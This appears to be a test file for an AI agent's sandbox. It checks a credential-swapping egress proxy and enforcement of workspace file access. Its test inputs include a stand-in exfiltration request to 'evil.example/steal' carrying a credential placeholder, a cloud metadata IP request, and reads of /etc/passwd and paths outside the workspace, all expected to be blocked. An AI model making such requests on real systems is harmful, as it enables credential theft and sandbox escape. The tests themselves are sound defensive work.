import http from "node:http";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { BACKGROUND_CONTEXT } from "@earendil-works/chord/context";
import type { ToolExecutionApi, ToolExecutionResult } from "@earendil-works/pi-durable";
import { afterEach, describe, expect, it } from "vite-plus/test";
import {
  createLocalSandboxConnection,
  localRuntime,
  startEgressProxy,
  type EgressProxy,
} from "../../../../packages/sandbox-sdk/src/index";
import { createSandboxToolkit } from "../../../../packages/agent/src/toolkits/sandbox";
import type { Capability } from "../../../../packages/agent/src/capabilities";

async function runTool(capability: Capability, name: string, args: Record<string, unknown>) {
  const tool = capability.extension.tools!.find((t) => t.name === name)!;
  const result = (await tool.execute(
    args as never,
    { conversationId: "test-conv-1" } as unknown as ToolExecutionApi,
    BACKGROUND_CONTEXT,
  )) as ToolExecutionResult;
  const text = (result.output ?? []).map((b) => (b.type === "text" ? b.text : "")).join("");
  return { ...result, text };
}

function proxyRequest(
  proxyPort: number,
  targetUrl: string,
  options: { method?: string; headers?: Record<string, string> } = {},
): Promise<{ status: number; body: string }> {
  return new Promise((resolve, reject) => {
    const req = http.request(
      {
        host: "127.0.0.1",
        port: proxyPort,
        method: options.method ?? "GET",
        path: targetUrl,
        headers: options.headers,
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on("data", (c: Buffer) => chunks.push(c));
        res.on("end", () =>
          resolve({ status: res.statusCode ?? 0, body: Buffer.concat(chunks).toString("utf8") }),
        );
      },
    );
    req.on("error", reject);
    req.end();
  });
}

describe("host-side egress & credential proxy", () => {
  const cleanups: (() => Promise<void>)[] = [];

  afterEach(async () => {
    for (const fn of cleanups.splice(0).reverse()) await fn();
  });

  it("swaps placeholders only for matching host/method/path, blocks stray hosts, and redacts echoed secrets", async () => {
    let seenAuth = "";
    const upstream = http.createServer((req, res) => {
      seenAuth = String(req.headers.authorization ?? "");
      res.writeHead(200, { "content-type": "text/plain" });
      res.end(`echo:${seenAuth}`);
    });
    await new Promise<void>((r) => upstream.listen(0, "127.0.0.1", r));
    cleanups.push(() => new Promise<void>((r) => upstream.close(() => r())));
    const upPort = (upstream.address() as { port: number }).port;

    const proxy: EgressProxy = await startEgressProxy({
      allowedHosts: ["127.0.0.1"],
      defaultAction: "deny",
      allowLoopback: true,
    });
    cleanups.push(() => proxy.close());

    const bound = proxy.bindSecret({
      id: "gh",
      secret: "ghp_real_secret_value_123",
      hosts: ["127.0.0.1"],
      methods: ["GET"],
      pathPrefixes: ["/repos/"],
    });

    const ok = await proxyRequest(proxy.port, `http://127.0.0.1:${upPort}/repos/acme`, {
      headers: { Authorization: `Bearer ${bound.placeholder}` },
    });
    expect(ok.status).toBe(200);
    expect(seenAuth).toBe("Bearer ghp_real_secret_value_123");
    expect(ok.body).toBe("echo:Bearer [REDACTED]");

    const badPath = await proxyRequest(proxy.port, `http://127.0.0.1:${upPort}/admin`, {
      headers: { Authorization: `Bearer ${bound.placeholder}` },
    });
    expect(badPath.status).toBe(403);

    const badMethod = await proxyRequest(proxy.port, `http://127.0.0.1:${upPort}/repos/acme`, {
      method: "DELETE",
      headers: { Authorization: `Bearer ${bound.placeholder}` },
    });
    expect(badMethod.status).toBe(403);

    const badHost = await proxyRequest(proxy.port, "http://evil.example/steal", {
      headers: { Authorization: `Bearer ${bound.placeholder}` },
    });
    expect(badHost.status).toBe(403);

    expect(proxy.explain().secretBindings).toHaveLength(1);
  });

  it("blocks private/metadata IPs by default", async () => {
    const proxy = await startEgressProxy({ defaultAction: "allow" });
    cleanups.push(() => proxy.close());
    const imds = await proxyRequest(proxy.port, "http://169.254.169.254/latest/meta-data/");
    expect(imds.status).toBe(403);
    expect(imds.body).toMatch(/private IP/i);
  });

  it("fails closed by default when no allowlist is configured", async () => {
    const proxy = await startEgressProxy();
    cleanups.push(() => proxy.close());
    const denied = await proxyRequest(proxy.port, "http://example.com/");
    expect(denied.status).toBe(403);
    expect(denied.body).toMatch(/denied/i);
  });
});

describe("local Tier-1 sandbox runtime + event-driven tools", () => {
  const dirs: string[] = [];

  afterEach(() => {
    for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true });
  });

  it("enforces workspaceAccess (rw / ro / none) and cleans scratch on close", async () => {
    const dir = mkdtempSync(join(tmpdir(), "ta-ws-"));
    dirs.push(dir);
    const rt = localRuntime({ workspaceDir: dir, workspaceAccess: "rw", isolation: "process" });
    await rt.connection.writeFile("hello.txt", "world");
    const read = await rt.connection.readFile("hello.txt");
    expect(read.bytes.toString("utf8")).toBe("world");
    expect(rt.explain().kind).toBe("local");
    rt.close();

    const ro = createLocalSandboxConnection({
      workspaceDir: dir,
      workspaceAccess: "ro",
      isolation: "process",
    });
    await expect(ro.writeFile("hello.txt", "nope")).rejects.toThrow(/read-only/);
    await expect(ro.readFile("/etc/passwd")).rejects.toThrow(/outside the sandbox/);
    await expect(ro.readFile("../outside.txt")).rejects.toThrow(/outside the sandbox/);
    ro.close();
  });

  it("persists cwd and exported env across exec calls when persist_session is true", async () => {
    const dir = mkdtempSync(join(tmpdir(), "ta-sess-"));
    dirs.push(dir);
    const conn = createLocalSandboxConnection({ workspaceDir: dir, isolation: "process" });
    try {
      const toolkit = createSandboxToolkit({ connection: conn });
      await runTool(toolkit, "exec", {
        command: "mkdir -p sub && cd sub && export MY_FLAG=42",
        persist_session: true,
      });
      const second = await runTool(toolkit, "exec", {
        command: 'printf "%s:%s" "$(basename "$PWD")" "$MY_FLAG"',
        persist_session: true,
      });
      expect(second.isError).toBeUndefined();
      expect(second.text).toContain("sub:42");
    } finally {
      conn.close();
    }
  });

  it("auto-backgrounds on yield_ms and reads only new bytes with from_offset", async () => {
    const dir = mkdtempSync(join(tmpdir(), "ta-bg-"));
    dirs.push(dir);
    const conn = createLocalSandboxConnection({ workspaceDir: dir, isolation: "process" });
    try {
      const toolkit = createSandboxToolkit({ connection: conn });
      const started = await runTool(toolkit, "exec", {
        command: 'echo "first-line"; sleep 0.8; echo "second-line"',
        yield_ms: 150,
      });
      const details = started.details as { taskId?: string; offset?: number; status?: string };
      expect(details.status).toBe("running");
      expect(details.taskId).toMatch(/^task_/);

      const waited = await runTool(toolkit, "process", {
        action: "wait",
        task_id: details.taskId!,
        wait_for: "exit",
        from_offset: details.offset ?? 0,
        timeout_ms: 5000,
      });
      expect(waited.text).toContain("exited (exit 0)");
      expect(waited.text).toContain("second-line");
      const afterDetails = waited.details as { nextOffset: number };

      const again = await runTool(toolkit, "process", {
        action: "read",
        task_id: details.taskId!,
        from_offset: afterDetails.nextOffset,
      });
      expect(again.text).not.toContain("second-line");
    } finally {
      conn.close();
    }
  });
});
